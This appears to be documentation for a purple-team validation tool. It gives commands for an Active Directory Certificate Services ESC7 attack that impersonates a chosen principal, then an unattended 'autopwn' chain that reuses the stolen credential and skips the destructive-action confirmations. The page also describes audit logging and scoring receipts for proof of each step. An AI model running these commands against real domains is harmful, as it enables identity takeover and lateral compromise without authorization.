# ESC7 pending-request operator command

Use a CA identity with certificate approval rights. Supply the CA and target
from your scan; the CLI has no engagement-specific address or account default.

```sh
purplesploit-validate run ADCS-ESC7-PENDING \
  --domain <domain> --dc-ip <dc-ip> --user <operator> \
  --target <ca-host> --param ca=<ca-name> --param template=<template> \
  --param impersonate=<target-principal> --param target_host=<proof-host> \
  --output <run-dir>
```

Provide authentication with the normal CLI credential option, or use
`--as-cred <principal@domain>` if the private store already has that identity.
The command previews the stages and asks for the standard mutation
confirmation. For a noninteractive run, add `--yes --allow-destructive`.

After a completed receipt, the recovered credential enters the private store.
To scan under it and continue the route through the same operator CLI:

```sh
purplesploit-validate autopwn --execute --dangerous --yes \
  --allow-destructive --domain <domain> --dc-ip <dc-ip> \
  --as-cred <principal@domain> --scope <dc-ip>,<ca-host> \
  --output <run-dir>
```

The autopwn scope must include every host the next discovered technique will
contact. The audit records the selected techniques and rollback status without
credential values. Each executed hop also writes a public receipt under
`<run-dir>/receipts/` for independent proof scoring. If the scorer's truth
facet uses canonical host IDs, supply `--host-alias <host>=<id>` for each
scored host.
